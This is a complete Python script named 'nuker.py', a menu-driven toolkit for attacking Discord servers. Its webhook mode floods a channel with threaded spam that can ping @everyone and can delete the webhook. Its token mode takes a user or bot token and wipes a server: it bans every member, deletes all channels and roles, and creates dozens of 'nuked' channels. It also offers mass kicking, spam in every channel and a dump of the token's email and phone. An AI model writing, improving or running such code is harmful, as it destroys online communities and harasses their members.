#!/usr/bin/env python3
# nuker.py — hybrid toolkit: webhooks + tokens (user/bot).
# Requires: pip install requests

import os
import sys
import json
import time
import threading

import requests

API = "https://discord.com/api/v9"

# ── ANSI (solid colors only, every use ends with RESET) ───────────────────────
R      = "\033[0m"
BOLD   = "\033[1m"
DIM    = "\033[2m"
CYAN   = "\033[96m"
BLUE   = "\033[94m"
GREEN  = "\033[92m"
YELLOW = "\033[93m"
RED    = "\033[91m"
WHITE  = "\033[97m"
GREY   = "\033[90m"

PRINT_LOCK = threading.Lock()

STATE = {"token": "NONE", "ping": "—", "proxy": "OFF"}

# ── HAZARD banner (solid two-tone, no animation) ──────────────────────────────
HAZARD_ART = [
    r"██╗  ██╗ █████╗ ███████╗ █████╗ ██████╗ ██████╗ ",
    r"██║  ██║██╔══██╗╚══███╔╝██╔══██╗██╔══██╗██╔══██╗",
    r"███████║███████║  ███╔╝ ███████║██████╔╝██║  ██║",
    r"██╔══██║██╔══██║ ███╔╝  ██╔══██║██╔══██╗██║  ██║",
    r"██║  ██║██║  ██║███████╗██║  ██║██║  ██║██████╔╝",
    r"╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═════╝ ",
]


# ── terminal helpers ──────────────────────────────────────────────────────────
def clear():
    os.system("cls" if os.name == "nt" else "clear")


def term_width(default=80):
    try:
        return os.get_terminal_size().columns
    except OSError:
        return default


def center(text, color=""):
    width = term_width()
    pad = max(0, (width - len(text)) // 2)
    print(" " * pad + color + text + R)


def type_out(text, color="", speed=0.005):
    """Typewriter for log lines only. Never used by the menu."""
    with PRINT_LOCK:
        sys.stdout.write(color)
        for ch in text:
            sys.stdout.write(ch)
            sys.stdout.flush()
            time.sleep(speed)
        sys.stdout.write(R + "\n")
        sys.stdout.flush()


def log(tag, msg, color=None):
    if color is None:
        color = GREEN if tag in (200, 201, 204) else YELLOW if tag == 429 else RED
    type_out(f"  [{tag}] {msg}", color)


def pause():
    print()
    input(f"  {GREY}press enter to return{R}")


def ask_int(prompt, default):
    try:
        return int(input(f"  {CYAN}>{R} {prompt} {CYAN}>{R} ").strip() or str(default))
    except ValueError:
        return default


# ── banner render (single pass, no flicker) ───────────────────────────────────
def print_hazard():
    """Top three rows bright yellow, bottom three bright red. No loop, no glitch."""
    split = len(HAZARD_ART) // 2
    for i, line in enumerate(HAZARD_ART):
        color = YELLOW if i < split else RED
        center(line, color)


# ── box chrome (solid cyan borders) ───────────────────────────────────────────
INNER = 58
BOX_W = INNER + 2


def box_indent():
    return " " * max(0, (term_width() - BOX_W) // 2)


def box_edge(left, fill, right):
    print(box_indent() + CYAN + left + fill * INNER + right + R)


def box_row(text, color=WHITE):
    field = (" " + text).ljust(INNER)[:INNER]
    print(box_indent() + CYAN + "║" + R + color + field + R + CYAN + "║" + R)


def box_blank():
    box_row("", WHITE)


def status_bar():
    bar = (f" [ TOKEN: {STATE['token']} ]  |  "
           f"[ PING: {STATE['ping']}ms ]  |  "
           f"[ PROXY: {STATE['proxy']} ] ")
    print()
    center(bar, GREY)


def note_ping(started):
    STATE["ping"] = f"{int((time.perf_counter() - started) * 1000)}"


# ── HTTP core (unchanged) ─────────────────────────────────────────────────────
def headers(auth):
    return {"Authorization": auth, "Content-Type": "application/json"}


def api(method, path, auth, retries=2, **kwargs):
    """Single call. Handles 429 with retry_after. Never raises. Returns Response|None."""
    url = path if path.startswith("http") else API + path
    for attempt in range(retries + 1):
        t0 = time.perf_counter()
        try:
            r = requests.request(method, url, headers=headers(auth),
                                 timeout=15, **kwargs)
        except requests.RequestException as exc:
            log("ERR", f"{method} {path} -> {exc}", RED)
            return None
        note_ping(t0)

        if r.status_code == 429:
            try:
                wait = float(r.json().get("retry_after", 1.0))
            except ValueError:
                wait = 1.0
            wait = min(max(wait, 0.05), 15.0)
            if attempt < retries:
                time.sleep(wait)
                continue
            log(429, f"{method} {path} rate-limited", YELLOW)
            return r

        try:
            if r.headers.get("X-RateLimit-Remaining") == "0":
                time.sleep(min(float(r.headers.get("X-RateLimit-Reset-After", 0.5)), 5.0))
        except (TypeError, ValueError):
            pass

        if r.status_code == 401:
            log(401, f"{method} {path} unauthorized", RED)
        elif r.status_code == 403:
            log(403, f"{method} {path} missing permissions", RED)
        elif r.status_code >= 400 and r.status_code not in (404,):
            log(r.status_code, f"{method} {path}", RED)
        return r
    return None


def jget(resp, default=None):
    if resp is None:
        return default
    try:
        return resp.json()
    except ValueError:
        return default


def run_parallel(tasks, workers=12):
    if not tasks:
        return
    lock = threading.Lock()
    cursor = [0]

    def worker():
        while True:
            with lock:
                if cursor[0] >= len(tasks):
                    return
                task = tasks[cursor[0]]
                cursor[0] += 1
            try:
                task()
            except Exception as exc:
                log("ERR", str(exc), RED)

    threads = [threading.Thread(target=worker, daemon=True)
               for _ in range(min(workers, len(tasks)))]
    for t in threads:
        t.start()
    for t in threads:
        t.join()


# ── screen composition ────────────────────────────────────────────────────────
def draw_screen(title, items, footer=""):
    """Clear, banner once, solid-cyan box, status bar. No flicker loop."""
    clear()
    print()
    print_hazard()
    print()

    box_edge("╔", "═", "╗")
    box_row(title.center(INNER - 1), BOLD + WHITE)
    box_edge("╠", "═", "╣")
    box_blank()

    for i, (name, _desc, _fn) in enumerate(items):
        box_row(f"  {YELLOW}[ {i + 1} ]{R} {WHITE}>{R} {WHITE}{name.upper()}{R}")

    if footer:
        box_blank()
        box_row(f"  {footer}", GREY)

    box_edge("╚", "═", "╝")
    status_bar()


def menu_loop(title, sub, state, items):
    """items: list of (name, desc, callable). Returns when the user backs out."""
    while True:
        draw_screen(title, items, footer=state)
        print()
        if sub:
            center(sub, GREY)
        print()
        choice = input(f"  {CYAN}>{R} choice {CYAN}>{R} ").strip()
        if choice == "0":
            return
        try:
            idx = int(choice) - 1
            if 0 <= idx < len(items):
                items[idx][2]()
                pause()
            else:
                log("ERR", "no such option", YELLOW)
                time.sleep(0.4)
        except ValueError:
            log("ERR", "numbers only", YELLOW)
            time.sleep(0.4)


# ══════════════════════════════════════════════════════════════════════════════
# WEBHOOK MODE  (logic unchanged)
# ══════════════════════════════════════════════════════════════════════════════
WEBHOOK_URL = ""


def wh_send(message):
    """POST one message to the webhook, retrying on 429."""
    while True:
        t0 = time.perf_counter()
        try:
            r = requests.post(WEBHOOK_URL, json={"content": message}, timeout=15)
        except requests.RequestException as exc:
            log("ERR", f"POST failed: {exc}", RED)
            return False
        note_ping(t0)
        if r.status_code == 429:
            try:
                wait = float(r.json().get("retry_after", 1.0))
            except ValueError:
                wait = 1.0
            time.sleep(min(max(wait, 0.05), 15.0))
            continue
        if r.status_code in (200, 204):
            return True
        if r.status_code == 404:
            log(404, "webhook gone", RED)
            return False
        log(r.status_code, "send rejected", RED)
        return False


def wh_info():
    try:
        r = requests.get(WEBHOOK_URL, timeout=15)
    except requests.RequestException as exc:
        log("ERR", f"GET failed: {exc}", RED)
        return
    if r.status_code != 200:
        log(r.status_code, "could not fetch webhook", RED)
        return
    data = jget(r, {}) or {}
    print()
    for k, v in [
        ("name",       data.get("name")),
        ("id",         data.get("id")),
        ("channel_id", data.get("channel_id")),
        ("guild_id",   data.get("guild_id")),
        ("type",       data.get("type")),
    ]:
        type_out(f"  [+] {k:<12} {v}", CYAN)


def wh_spam():
    message = input(f"  {CYAN}>{R} message {CYAN}>{R} ").strip()
    if not message:
        log("ERR", "empty message", RED)
        return
    ping = input(f"  {CYAN}>{R} @everyone? (y/n) {CYAN}>{R} ").strip().lower()
    if ping == "y":
        message = "@everyone " + message
    total = max(1, ask_int("count", 100))
    workers = max(1, min(ask_int("threads", 10), total, 50))

    base, extra = divmod(total, workers)
    sent = [0]
    lock = threading.Lock()
    threads = []

    def worker(n):
        for _ in range(n):
            if not wh_send(message):
                return
            with lock:
                sent[0] += 1

    print()
    for i in range(workers):
        n = base + (1 if i < extra else 0)
        if n <= 0:
            continue
        t = threading.Thread(target=worker, args=(n,), daemon=True)
        threads.append(t)
        t.start()
    for t in threads:
        t.join()
    log(200, f"dispatched {sent[0]}/{total}")


def wh_delete():
    if input(f"  {YELLOW}>{R} delete this webhook? (y/n) {YELLOW}>{R} ").strip().lower() != "y":
        log("ABT", "cancelled", YELLOW)
        return
    try:
        r = requests.delete(WEBHOOK_URL, timeout=15)
    except requests.RequestException as exc:
        log("ERR", f"DELETE failed: {exc}", RED)
        return
    if r.status_code in (200, 204):
        log(r.status_code, "webhook deleted")
    else:
        log(r.status_code, "delete rejected", RED)


def webhook_mode():
    global WEBHOOK_URL
    clear()
    print()
    print_hazard()
    print()
    box_edge("╔", "═", "╗")
    box_row("  WEBHOOK AUTH".center(INNER - 1), BOLD + WHITE)
    box_edge("╚", "═", "╝")
    print()
    while True:
        url = input(f"  {CYAN}>{R} webhook url {CYAN}>{R} ").strip()
        if url.startswith("https://discord.com/api/webhooks/"):
            WEBHOOK_URL = url
            STATE["token"] = "WEBHOOK"
            break
        log("ERR", "not a discord webhook url", RED)

    state = WEBHOOK_URL[:52] + "..." if len(WEBHOOK_URL) > 52 else WEBHOOK_URL
    menu_loop("WEBHOOK MODE", "", state, [
        ("Webhook Info",   "name, id, channel id",       wh_info),
        ("Spam Webhook",   "threaded flood + @everyone", wh_spam),
        ("Delete Webhook", "irreversible",               wh_delete),
    ])


# ══════════════════════════════════════════════════════════════════════════════
# TOKEN MODE  (logic unchanged)
# ══════════════════════════════════════════════════════════════════════════════
AUTH = ""


def fetch_members(gid):
    members, after = [], "0"
    while True:
        page = jget(api("GET",
                        f"/guilds/{gid}/members?limit=1000&after={after}", AUTH), [])
        if not page:
            break
        members.extend(page)
        after = page[-1]["user"]["id"]
        if len(page) < 1000:
            break
    return members


def tk_nuke(gid):
    channels = jget(api("GET", f"/guilds/{gid}/channels", AUTH), [])
    roles    = jget(api("GET", f"/guilds/{gid}/roles", AUTH), [])
    members  = fetch_members(gid)
    log(200, f"{len(channels)} channels / {len(roles)} roles / {len(members)} members")

    tasks = []
    for m in members:
        uid = m["user"]["id"]
        tasks.append(lambda u=uid: api("PUT", f"/guilds/{gid}/bans/{u}", AUTH,
                                       json={"delete_message_seconds": 0}))
    for ch in channels:
        cid = ch["id"]
        tasks.append(lambda c=cid: api("DELETE", f"/channels/{c}", AUTH))
    for role in roles:
        rid = role["id"]
        if rid == gid:
            continue
        tasks.append(lambda r=rid: api("DELETE", f"/guilds/{gid}/roles/{r}", AUTH))
    run_parallel(tasks, workers=16)

    spam = [lambda n=f"nuked-{i:02d}": api("POST", f"/guilds/{gid}/channels", AUTH,
                                           json={"name": n, "type": 0})
            for i in range(40)]
    run_parallel(spam, workers=10)
    log(200, "nuke complete")


def tk_ban_all(gid):
    members = fetch_members(gid)
    log(200, f"banning {len(members)} members")
    run_parallel([lambda u=m["user"]["id"]: api(
        "PUT", f"/guilds/{gid}/bans/{u}", AUTH,
        json={"delete_message_seconds": 0}) for m in members], workers=16)
    log(200, "ban sweep done")


def tk_kick_all(gid):
    members = fetch_members(gid)
    log(200, f"kicking {len(members)} members")
    run_parallel([lambda u=m["user"]["id"]: api(
        "DELETE", f"/guilds/{gid}/members/{u}", AUTH) for m in members], workers=16)
    log(200, "kick sweep done")


def tk_leave(gid):
    r = api("DELETE", f"/users/@me/guilds/{gid}", AUTH)
    if r is not None and r.status_code in (200, 204):
        log(r.status_code, f"left {gid}")
    else:
        log(getattr(r, "status_code", "ERR"), "leave failed")


def tk_info():
    data = jget(api("GET", "/users/@me", AUTH))
    if not data:
        log("ERR", "no data returned", RED)
        return
    print()
    for k, v in [
        ("id",            data.get("id")),
        ("username",      data.get("username")),
        ("discriminator", data.get("discriminator")),
        ("global_name",   data.get("global_name")),
        ("bot",           data.get("bot")),
        ("email",         data.get("email")),
        ("phone",         data.get("phone")),
        ("verified",      data.get("verified")),
        ("mfa_enabled",   data.get("mfa_enabled")),
        ("premium_type",  data.get("premium_type")),
        ("locale",        data.get("locale")),
        ("flags",         data.get("flags")),
    ]:
        type_out(f"  [+] {k:<14} {v}", CYAN)


def blast_send(cid, message):
    """POST one message into a channel, retrying on 429. Returns True on success."""
    while True:
        r = api("POST", f"/channels/{cid}/messages", AUTH,
                json={"content": message}, retries=0)
        if r is None:
            return False
        if r.status_code == 429:
            try:
                wait = float(r.json().get("retry_after", 1.0))
            except ValueError:
                wait = 1.0
            time.sleep(min(max(wait, 0.05), 15.0))
            continue
        if r.status_code in (200, 201):
            return True
        if r.status_code in (403, 404):
            return False
        log(r.status_code, f"channel {cid} rejected", RED)
        return False


def tk_blast(gid):
    chans = jget(api("GET", f"/guilds/{gid}/channels", AUTH), [])
    targets = [c for c in chans if c.get("type") in (0, 2, 5, 15)]
    if not targets:
        log("ERR", "no text/voice/announcement/forum channels", YELLOW)
        return
    log(200, f"{len(targets)} channels targeted (text/voice/announcement/forum)")

    message = input(f"  {CYAN}>{R} message {CYAN}>{R} ").strip()
    if not message:
        log("ERR", "empty message", RED)
        return
    count = max(1, ask_int("messages per channel", 5))

    print()
    sem = threading.Semaphore(25)
    sent = [0]
    lock = threading.Lock()

    def worker(cid):
        with sem:
            for _ in range(count):
                if not blast_send(cid, message):
                    return
                with lock:
                    sent[0] += 1

    threads = []
    for ch in targets:
        t = threading.Thread(target=worker, args=(ch["id"],), daemon=True)
        threads.append(t)
        t.start()
    for t in threads:
        t.join()

    log(200, f"dispatched {sent[0]}/{len(targets) * count} messages")


def resolve_auth(raw):
    """Accept raw user token or bot token. Try plain, then Bot prefix."""
    candidates = [raw] if raw.lower().startswith("bot ") else [raw, "Bot " + raw]
    for cand in candidates:
        r = api("GET", "/users/@me", cand, retries=0)
        if r is not None and r.status_code == 200:
            return cand, jget(r, {}) or {}
    return raw, {}


def token_mode():
    global AUTH
    clear()
    print()
    print_hazard()
    print()
    box_edge("╔", "═", "╗")
    box_row("  TOKEN AUTH".center(INNER - 1), BOLD + WHITE)
    box_edge("╚", "═", "╝")
    print()
    raw = input(f"  {CYAN}>{R} token {CYAN}>{R} ").strip()
    if not raw:
        log("ERR", "no token", RED)
        return
    AUTH, me = resolve_auth(raw)
    if me:
        STATE["token"] = "VALID"
        log(200, f"authenticated as {me.get('username')} "
                 f"({'bot' if me.get('bot') else 'user'})")
    else:
        STATE["token"] = "INVALID"
        log("ERR", "token did not validate — continuing anyway", YELLOW)

    gid = ""
    if os.path.exists("config.json"):
        try:
            with open("config.json", "r", encoding="utf-8") as fh:
                gid = str(json.load(fh).get("guild_id", "")).strip()
        except (ValueError, OSError):
            gid = ""
        if gid:
            log(200, f"config.json guild_id = {gid}")
    if not gid:
        gid = input(f"  {CYAN}>{R} guild id {CYAN}>{R} ").strip()
    if not gid:
        log("ERR", "no guild id", RED)
        return

    who = me.get("username", "?")
    state = f"user {who}  •  guild {gid}"
    menu_loop("TOKEN MODE", "", state, [
        ("Nuke Server",      "channels, roles, bans, spam", lambda: tk_nuke(gid)),
        ("Ban All Members",  "ban sweep",                   lambda: tk_ban_all(gid)),
        ("Kick All Members", "kick sweep",                  lambda: tk_kick_all(gid)),
        ("Leave Server",     "abandon guild",               lambda: tk_leave(gid)),
        ("Token Info",       "account details",             tk_info),
        ("Blast Channels",   "every channel, threaded",     lambda: tk_blast(gid)),
    ])


# ══════════════════════════════════════════════════════════════════════════════
# STARTUP
# ══════════════════════════════════════════════════════════════════════════════
def startup_menu():
    items = [
        ("Use Webhook", "single channel", 1),
        ("Use Token (User/Bot)", "full control", 2),
        ("Exit", "close the bench", 0),
    ]
    clear()
    print()
    print_hazard()
    print()
    box_edge("╔", "═", "╗")
    box_row("  SELECT ACCESS VECTOR".center(INNER - 1), BOLD + WHITE)
    box_edge("╠", "═", "╣")
    box_blank()
    for i, (name, _d, _k) in enumerate(items):
        box_row(f"  {YELLOW}[ {i + 1} ]{R} {WHITE}>{R} {WHITE}{name.upper()}{R}")
    box_edge("╚", "═", "╝")
    status_bar()
    print()
    return input(f"  {CYAN}>{R} mode {CYAN}>{R} ").strip()


def main():
    while True:
        choice = startup_menu()
        if choice == "1":
            webhook_mode()
        elif choice == "2":
            token_mode()
        elif choice in ("0", "3"):
            clear()
            print()
            type_out("  bench light off. stay dangerous.", GREY)
            print()
            return
        else:
            log("ERR", "no such option", YELLOW)
            time.sleep(0.4)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        clear()
        print()
        type_out("  interrupted. bench stays lit.", GREY)
        print()
